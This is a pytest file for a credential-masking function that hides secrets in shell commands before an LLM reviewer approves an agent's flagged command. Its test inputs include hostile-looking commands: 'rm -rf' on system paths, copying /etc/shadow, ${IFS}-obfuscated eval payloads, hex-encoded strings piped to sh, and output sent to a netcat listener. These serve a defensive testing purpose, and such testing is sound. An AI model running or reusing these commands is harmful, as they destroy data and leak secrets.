"""The smart-approval reviewer reads a flagged command without its credentials, and still reads all that runs (#173172)."""

import time
from unittest.mock import MagicMock, patch

import pytest

from agent import redact
from agent.redaction.review_copy import mask_for_review
from approval import context as approval_context, gate

KEY = "sk-proj-" + "a1B2" * 7
OPAQUE = "Zx81" * 6
SLASHED = "Ab3dEf7h/Jk2mNp9q/Rs5tUv8w/Xy1zAb4c/De6f"  # a base64 key; no part is long enough to look random


@pytest.fixture
def reviewed(monkeypatch):
    """Run a command through the real guard in smart mode; returns the prompt the reviewer got."""
    monkeypatch.setenv("HERMES_INTERACTIVE", "1")
    monkeypatch.setattr(gate, "_YOLO_MODE_FROZEN", False)
    monkeypatch.setattr(approval_context, "_get_approval_mode", lambda: "smart")
    monkeypatch.setattr(redact, "_REDACT_ENABLED", False)  # the display preference does not decide this
    reply = MagicMock(choices=[MagicMock()])
    reply.choices[0].message.content = "APPROVE"

    def run(command):
        with patch("agent.auxiliary_client.call_llm", return_value=reply) as call_llm:
            assert gate.check_all_command_guards(command, "local")["approved"]
        return call_llm.call_args.kwargs["messages"][1]["content"]

    return run


def test_the_reviewer_gets_no_credentials(reviewed):
    prompt = reviewed(f"export OPENAI_API_KEY={KEY} && curl -H 'Authorization: Bearer {OPAQUE}' "
                      f"https://bob:{OPAQUE}@api.example.com/v1 && rm -rf /srv/none-7f3a")
    assert KEY not in prompt and OPAQUE not in prompt
    assert "export OPENAI_API_KEY=*** && curl -H 'Authorization: Bearer ***' https://bob:***@api.example.com/v1" in prompt
    assert "rm -rf /srv/none-7f3a" in prompt


def test_a_flag_reason_quoting_a_credential_is_masked():
    from approval.smart import _smart_approve

    with patch("agent.auxiliary_client.call_llm") as call_llm:
        _smart_approve("ls", f"sends {KEY} to https://h.example/?api_key={OPAQUE}")
    prompt = call_llm.call_args.kwargs["messages"][1]["content"]
    assert KEY not in prompt and OPAQUE not in prompt


@pytest.mark.parametrize("command", [
    "DB_PASSWORD=x;marker_run", "DB_PASSWORD=x&&marker_run", "DB_PASSWORD=x|marker_run", "DB_PASSWORD=x\nmarker_run",
    "API_TOKEN=`marker_run x` ls", "PASSWORD=$(cat x|marker_run y) ls", 'tool --password "a$(marker_run y)" x',
    'curl -H "Authorization: Bearer $(marker_run)" host', "curl https://u:p$(marker_run)@h.example/",
    "password=marker_run2Format()", "DB_PASSWORD='marker_run /srv/x' sh -c '$DB_PASSWORD'",
    "echo '-----BEGIN PRIVATE KEY-----'\nmarker_run\necho '-----END PRIVATE KEY-----'",
    "DB_PASSWORD=/srv/marker_run/Data2; rm -r $DB_PASSWORD", "API_TOKEN=marker_run_every_unit; $API_TOKEN",
])
def test_nothing_that_runs_is_masked(command):
    assert redact.redact_sensitive_text(command, force=True) != command  # the display redactor reads a secret here
    assert mask_for_review(command) == command


@pytest.mark.parametrize("command", [
    "AUTH_URL=https://login.example.com/token; curl $AUTH_URL", "curl --token=https://h.example/marker_run",
    "curl 'https://h.example/?AUTH_URL=https://other.example/marker_run'",
    "curl 'https://h.example/run?code=os.system%28Marker2%29'", "curl 'https://h.example/run?code=marker+--Run2+everything'",
    f"curl 'https://h.example/?key=https://other.example/{OPAQUE}'",
    "API_TOKEN=Users/Ann/Projects2024/CleanupScripts/Run; $API_TOKEN",
    "API_TOKEN=en/US/docs/v1/API/SDK/v2/2026/12/29; ls $API_TOKEN",
    f"API_TOKEN=builds/{'9d6ee7d3' * 5}/Out; ls $API_TOKEN",
    "true&API_TOKEN=marker_run2Format()", f"curl 'https://h.example/?commit={OPAQUE}'",
])
def test_destinations_and_paths_stay(command):
    assert mask_for_review(command) == command


@pytest.mark.parametrize("command", [
    f"curl -H 'Authorization: Bearer {SLASHED}' https://h.example", f"export AWS_SECRET_ACCESS_KEY={SLASHED} && ls",
    f"curl 'https://h.example/?api_key={OPAQUE}'", f"curl 'https://h.example/?a=1&token[]={OPAQUE}&b=2'",
    f"curl 'https://h.example/?sig={SLASHED.replace('/', '%2F')}%3D'",
    f"API_URL=https://bob:{OPAQUE}@h.example/v1 ls",
])
def test_only_the_credential_is_masked(command):
    expected = command
    for value in (SLASHED.replace("/", "%2F") + "%3D", SLASHED, OPAQUE):
        expected = expected.replace(value, "***")
    assert mask_for_review(command) == expected


def test_a_private_key_body_is_masked():
    body = "MIIEvQIBADANBgkqhkiG9w0BAQEFAASC" * 2
    text = f"cat > k <<'EOF'\n-----BEGIN PRIVATE KEY-----\n{body}\n-----END PRIVATE KEY-----\nEOF\nchmod 777 k"
    assert mask_for_review(text) == text.replace(body, "***")


@pytest.mark.parametrize("command", [
    "TOKEN_FILE=Prod-Customer-Database-2024.sqlite3; rm -f $TOKEN_FILE", "SECRET_NAME=prod-db-cluster-01-primary; dropdb $SECRET_NAME",
    "mytool --token Wipe_All_Backups_2024.sh && bash Wipe_All_Backups_2024.sh",
    "mytool --token ProdDbCluster01Primary && rm -rf ProdDbCluster01Primary",
    "TOKEN_FILE=/srv/backups/ProdDbCluster01Primary; rm -rf $TOKEN_FILE",
    "DB_PASSWORD=build/Release2024Artifacts01/../../etc; rm -rf $DB_PASSWORD",
    "TOKEN_PATH=build/x86/v4l2/h264/yuv420p; rm -rf $TOKEN_PATH", "curl 'https://h.example/?key=/srv/s3/v2/x86/v4l2/h264/mp4'",
    "TOKEN_FILE=addPairToJSMap.js; rm $TOKEN_FILE", "API_TOKEN=getElementByIdOrName2; $API_TOKEN",
    "git clone ssh://deploybot@h.example/x", "rm -rf /srv/sk-prod-backup-2024/data",
    "tool --password=/srv/prod/data,https://h.example", "curl -X DELETE https://h.example/api/--password=foobarbaz123/../prod",
    f"token={OPAQUE}()", f"true &code={OPAQUE}; $code", f"curl https://h.example/?a=1&code={OPAQUE}; $code",
    "echo '-----BEGIN PRIVATE KEY-----'\nmarker_run\nreboot\n/srv/MarkerRun/Data2\necho '-----END PRIVATE KEY-----'",
])
def test_names_and_paths_can_be_read_where_a_key_is_expected(command):
    assert mask_for_review(command) == command


@pytest.mark.parametrize("command, expected", [
    ("rm -rf /tmp/{}/../../etc", "rm -rf /tmp/***/../../etc"), ("cp /etc/shadow /tmp/{}/../out", "cp /etc/shadow /tmp/***/../out"),
    ("API_TOKEN={},AUTH_URL=https://h.example/x", "API_TOKEN=***,AUTH_URL=https://h.example/x"),
    ("https://h.example/x,API_TOKEN={}", "https://h.example/x,API_TOKEN=***"),
    ("git clone https://x-access-token:{}@h.example/Org/Repo.git", "git clone https://x-access-token:***@h.example/Org/Repo.git"),
    ("git clone https://{}@h.example/Org/Repo.git", "git clone https://***@h.example/Org/Repo.git"),
    ("psql postgres://bob:p@{}@h.example/db", "psql postgres://bob:***@h.example/db"),
    ("psql postgres://app@db1:{}@db1.example/x", "psql postgres://app@db1:***@db1.example/x"),
    ("helm --set url=https://h.example,a=ann@x.example,b=bob@x.example,token={}", "helm --set url=https://h.example,a=ann@x.example,b=bob@x.example,token=***"),
    ("tool --token {0} && echo {0}", "tool --token *** && echo ***"),
])
@pytest.mark.parametrize("key", [KEY, "sk-proj-" + "abc123def456"])
def test_a_key_is_masked_and_what_stands_next_to_it_stays(command, expected, key):
    assert mask_for_review(command.format(key)) == expected


@pytest.mark.parametrize("value", [
    "aB1cD2eF3gH4iJ5kL6.mN7oP8", "ABCDEFGHIJKLMNOPQRSTUVWXYZ012345", "aBcDeFgHiJkLmNoPqRsTuVwXyZ", "abc123def456ghi789jk",
    "a1B2c3D4e5/f6G7h8I9j0K1l2M3n4O5p6Q7r", "xoxd-" + "abc123def456/ghi789jkl", "ghp_" + "abcdefghijklmnopqrstuvwxyz123456",
    "550e8400-e29b-41d4-a716-446655440000", "9d6ee7d3" * 4, "kjdfmwqz2xvbtnr5lchgpwei",
])
def test_a_key_of_any_common_shape_is_masked(value):
    assert mask_for_review(f"export SERVICE_TOKEN={value} && ls") == "export SERVICE_TOKEN=*** && ls"


def test_a_key_that_starts_like_a_path_is_masked():
    assert mask_for_review(f"export AWS_SECRET_ACCESS_KEY=/{SLASHED}") == "export AWS_SECRET_ACCESS_KEY=/" + "/".join(["***"] * 5)


@pytest.mark.parametrize("url", [
    '"https://h.example/?a=1&x=$FOO&api_key={}"', "\"https://h.example/?a=(1);{{b}}'&key={}\"", "https://h.example/?a=1\\&key={}",
    '-H "Referer: https://h.example/?a=1&api_key={}"', '"$BASE/?a=1&sig={}"', "https://bob:ab,X={}@h.example/x",
])
def test_a_url_ends_where_the_shell_ends_it(url):
    masked = mask_for_review("curl " + url.format(OPAQUE))
    assert masked == "curl " + url.format("***").replace("ab,X=", "")


def test_an_ampersand_in_a_here_document_does_not_end_a_url():
    command = "cat > .env <<'EOF'\nBLOB_URL=https://h.example/c?sv=1&sig={}\nEOF"
    assert mask_for_review(command.format(OPAQUE)) == command.format("***")


def test_a_long_run_of_capitals_takes_no_time():
    started = time.monotonic()
    assert mask_for_review("API_TOKEN=" + "A" * 50_000 + "=").startswith("API_TOKEN=")
    assert time.monotonic() - started < 5  # 0.01 s; over 10 s when every start position rescans the run


def test_a_long_run_of_separators_after_a_key_prefix_takes_no_time():
    started = time.monotonic()
    assert mask_for_review("rm sk-proj-" + "_" * 26 + "YOUR_TOKEN") == "rm ***"
    assert time.monotonic() - started < 5  # 1 ms; twice as long for every further separator when they can be split


def test_a_plus_in_a_url_key_is_not_a_blank():
    assert mask_for_review(f"curl 'https://h.example/?api_key={SLASHED.replace('/', '+')}'") == "curl 'https://h.example/?api_key=***'"


PUNCTUATED = "Xk9mP2q$vL8&nR4t;Zw7"  # in quotes the shell reads none of it


@pytest.mark.parametrize("command", [
    "PGPASSWORD='{}' psql -h db.example", "mytool --password '{}' x", "mytool --password='{}'", "sh -c \"PGPASSWORD='{}' psql\"",
    "psql 'postgres://bob:{}@h.example/db'", "curl 'https://h.example/?a=1&api_key={}'",
    "curl -d '{{\"password\":\"{}\"}}' https://h.example", "mytool --password '{0}' && echo '{0}'",
])
def test_a_quoted_password_with_punctuation_is_judged_as_a_whole(command):
    value, masked = PUNCTUATED, "***$***&***;***"
    if "api_key" in command:  # ``&`` starts the next parameter
        value, masked = value.replace("&", "|"), masked.replace("&", "|")
    assert mask_for_review(command.format(value)) == command.format(masked)


@pytest.mark.parametrize("value, masked", [
    ("Xk9mP2q/vL8!nR4@Zw7", "***/***!***@***"), ("Xk9mP2/q$vL8&nR4/t;Zw7", "***/q$***&***/t;***"),
    ("aB3,nR4=Zw7xK9pQ2", "***,***=***"), ("aB3:cD4=eF5gH6iJ7kL8", "***:***=***"),
    ("Xk9mP2q!vL8nR4/../../etc;marker_run", "***/../../etc;marker_run"),
])
def test_a_slash_or_a_name_inside_a_password_does_not_save_it(value, masked):
    assert mask_for_review(f"PGPASSWORD='{value}' psql") == f"PGPASSWORD='{masked}' psql"


def test_an_unquoted_password_with_a_slash_and_punctuation_is_masked():
    assert mask_for_review("tool --password=Xk9mP2q/vL8!nR4@Zw7") == "tool --password=***/***!***@***"


@pytest.mark.parametrize("command, expected", [
    ("sh -c 'DB_PASSWORD={};id;whoami'", "sh -c 'DB_PASSWORD=***;id;whoami'"),
    ("sh -c 'curl https://h.example/?api_key={};id;whoami'", "sh -c 'curl https://h.example/?api_key=***;id;whoami'"),
    ("'a';marker_run;'b' --token '{}'", "'a';marker_run;'b' --token '***'"),
    ("echo 'API_TOKEN=';marker_run;'b' {}", "echo 'API_TOKEN=';marker_run;'b' {}"),
    ("DB_PASSWORD='rm${{IFS}}-rf${{IFS}}/etc/App2'; eval $DB_PASSWORD", "DB_PASSWORD='rm${{IFS}}-rf${{IFS}}/etc/App2'; eval $DB_PASSWORD"),
    ("TOKEN_EXPIRY='2026-12-29T12:00:00Z' x", "TOKEN_EXPIRY='2026-12-29T12:00:00Z' x"),
    ("curl 'https://h.example/?code=os.system(Marker2)|id'", "curl 'https://h.example/?code=os.system(Marker2)|id'"),
])
def test_what_an_inner_shell_runs_stays(command, expected):
    assert mask_for_review(command.format(OPAQUE)) == expected.format(OPAQUE)


@pytest.mark.parametrize("command", [
    'DB_PASSWORD="$aB1cD2$eF3gH4" x', "curl https://h.example/?key=$aB1cD2$eF3gH4", 'curl "https://h.example/?key=$aB1cD2$eF3gH4"',
    "DB_PASSWORD='runAllX2;stopAllY3' x", "DB_PASSWORD='aB1;cD2;x' x", "DB_PASSWORD='x86;h264;v4l2;aB' x", "curl 'https://h.example/?commit=Xk9mP2q$vL8|nR4t'",
])
def test_expansions_names_and_other_parameters_stay(command):
    assert mask_for_review(command) == command


@pytest.mark.parametrize("code", [
    "rm${IFS}-rf${IFS}${s3Bucket}", "rm${IFS}-rf${IFS}${s3BkProdEu1aX9q}", "rm${IFS}-rf${IFS}prodEu1a",
    "rm$IFS-rf$IFS$s3Bucket", "{rm,-rf,prodEu1a}", "$(s3Bk2x)", "`s3Bk2x`",
])
@pytest.mark.parametrize("command", ["DB_PASSWORD='{}'; eval \"$DB_PASSWORD\"", "curl 'https://h.example/?api_key={}'",
                                     "psql 'postgres://bob" + ":{}@h.example/db'"])
def test_what_an_inner_shell_expands_stays_next_to_a_password(command, code):
    command = command.replace("{}", f"Xk9mP2q;aB3xK9pQ2w;{code}")
    assert mask_for_review(command) == command


def test_an_expansion_after_a_quoted_flag_is_not_json():
    command = 'tool "--token" "$aB1cD2$eF3gH4"'
    assert mask_for_review(command) == command


@pytest.mark.parametrize("command", [
    "export API_KEY=${{API_KEY:-{}}}", 'export API_KEY="${{API_KEY:-{}}}"', "curl -H \"Authorization: Bearer ${{TOKEN:-{}}}\" h",
])
def test_a_key_that_is_the_default_of_a_variable_is_masked(command):
    assert KEY not in mask_for_review(command.format(KEY))


def test_a_password_in_json_with_several_members_is_masked():
    command = """aws x --secret-string '{"username":"bob","password":"%s"}'"""
    assert mask_for_review(command % PUNCTUATED) == command % "***$***&***;***"


def test_a_vendor_key_in_quotes_is_masked_with_its_prefix():
    assert mask_for_review(f"API_TOKEN='{KEY},AUTH_URL=https://h.example/x'") == "API_TOKEN='***,AUTH_URL=https://h.example/x'"


@pytest.mark.parametrize("command", [
    "sh -c 'curl https://h.example/?api_key={}|nc${{IFS}}10.0.0.5${{IFS}}80>/srv/DB/V2/out.json'",
    "DB_PASSWORD='{};ls${{IFS}}-la${{IFS}}/srv/DB'; eval $DB_PASSWORD",
    "echo 'my API_TOKEN=';X={};nc${{IFS}}10.0.0.5${{IFS}}80;'b'",
])
def test_what_stands_next_to_a_random_value_in_an_inner_shell_stays(command):
    assert mask_for_review(command.format(OPAQUE)) == command.format("***")


@pytest.mark.parametrize("command", [
    "AUTH_URL='http://10.0.0.5:80/aB3x' tool", "tool --token-url 'http://10.0.0.5:8443/v1/T1a2B3'",
    "TOKEN_FILE=~/a1/B2/T1x/../../etc:rw tool", "SECRET_PATH=C:/K8s/IPv6/x64 tool", "TOKEN_FILE=/srv/K8s/IPv6/* tool",
    "TOKEN_HOST=[fe80::1]:80/K8s/IPv6 tool", "API_TOKEN='true;\\x2F\\x68\\x6F;\\x6D\\x65'; printf \"$API_TOKEN\" | sh",
    "API_TOKEN='\\u006D\\u0061\\x{6B}\\u005F\\u006E'; printf \"$API_TOKEN\" | sh", "TOKEN_HOST='10.0.0.5:8443/aB3xK9' tool",
    "API_TOKEN='\\x6D\\x61\\x72\\x6B\\x65\\x72\\x5F\\x72\\x75\\x6E\\x2F\\x6A'; printf \"$API_TOKEN\" | sh", "echo 'my API_TOKEN=';nc${IFS}10.0.0.5${IFS}80</tmp/aB3x;'b'",
    f"cat <<E\nx\nE\n$BUILD&code={OPAQUE}; $code", f"sh -c 'true&code={OPAQUE};id'",
])
def test_destinations_and_assignments_near_quotes_stay(command):
    assert mask_for_review(command) == command


@pytest.mark.parametrize("command", [
    'curl -d "{{\\"password\\":\\"{}\\"}}" https://h.example', 'psql "postgres://bob:{}@$DB_HOST/db"',
    'curl "https://h.example/?a=$A&api_key={}"', 'ssh db "PGPASSWORD=\\"{}\\" psql"', 'bash -c "tool --password \\"{}\\" x"',
])
def test_a_password_in_double_quotes_that_expand_elsewhere_is_masked(command):
    assert mask_for_review(command.format("Xk9mP2q!vL8;nR4tZw7")) == command.format("***!***;***")


@pytest.mark.parametrize("text", ["?a=" * 60_000, "?a=" * 60_000 + "("])
def test_many_url_parameters_take_no_time(text):
    started = time.monotonic()
    assert mask_for_review(f"curl 'https://h.example/{text}'") == f"curl 'https://h.example/{text}'"
    assert time.monotonic() - started < 5  # 0.05 s; over a minute when each parameter looks at all that follow


@pytest.mark.parametrize("run", ["aB1:" * 50_000, ":" * 200_000])
def test_many_colons_before_a_slash_take_no_time(run):
    started = time.monotonic()
    assert mask_for_review(f"TOKEN='{run}/x'").startswith("TOKEN='")
    assert time.monotonic() - started < 5  # 0.2 s; over 10 s when every colon looks at the rest again


@pytest.mark.parametrize("semicolon", ["%3bid", "%3Bid"])
def test_a_percent_encoded_command_after_a_random_value_stays(semicolon):
    masked = mask_for_review(f"curl 'https://h.example/?code=Xk9mP2qL8nR4tZw7Bv3{semicolon}'")
    assert masked == f"curl 'https://h.example/?code=***{semicolon}'"


def test_a_percent_encoded_password_in_a_url_is_masked():
    assert mask_for_review("curl 'https://h.example/?api_key=Xk9mP2q%24vL8%26nR4t'") == "curl 'https://h.example/?api_key=***%24***%26***'"


@pytest.mark.parametrize("url", ['"$BLOB_URL&sig={}"', '"${{BLOB_URL}}/c&sig={}"', '"$BLOB_URL""&sig={}"', "$BLOB_URL\\&sig={}"])
def test_a_parameter_after_a_url_in_a_variable_is_masked(url):
    assert mask_for_review("curl " + url.format(OPAQUE)) == "curl " + url.format("***")


def test_an_assignment_after_a_variable_and_an_ampersand_stays():
    command = f"$BUILD&code={OPAQUE}; $code"
    assert mask_for_review(command) == command


@pytest.mark.parametrize("eol", ["\n", "\r\n", "\\n"])
@pytest.mark.parametrize("kind", ["RSA PRIVATE KEY", "OPENSSH PRIVATE KEY", "PGP PRIVATE KEY BLOCK"])
def test_every_line_of_a_private_key_is_masked(kind, eol):
    lines = ["MIIEvQIBADANBgkqhkiG9w0BAQEFAASC" * 2, "UODN6OYepU/n/z3Bh1BwUMdJ+A==", "wTsEU4foBkNWN/JY0e/1Bw==",
             "j0+nXj/8gc7H7jvQVp/omOpa", "P+DugflZXsLb/linkoIFAAAAAWEBAgME", "x9Kq"]
    block = eol.join([f"-----BEGIN {kind}-----", "{}", f"-----END {kind}-----"])
    command = f"printf '%s' '{block}' > k; chmod 777 k"
    assert mask_for_review(command.format(eol.join(lines))) == command.format(eol.join(["***"] * len(lines)))


def test_a_putty_key_is_masked():
    body = "\n".join(["AAABAQDkUZPuwlHD9nS+4Zo/8f3Kx2Rq" * 2] * 2)
    command = f"cat > k.ppk <<'EOF'\nPrivate-Lines: 2\n{body}\nPrivate-MAC: 1\nEOF"
    assert mask_for_review(command) == command.replace(body, "***\n***")


def test_a_registered_vault_value_is_masked_whatever_it_looks_like():
    redact.register_vault_redaction_value("plainword")
    try:
        assert "plainword" not in mask_for_review("tool login plainword")
    finally:
        redact.clear_vault_redaction_values()
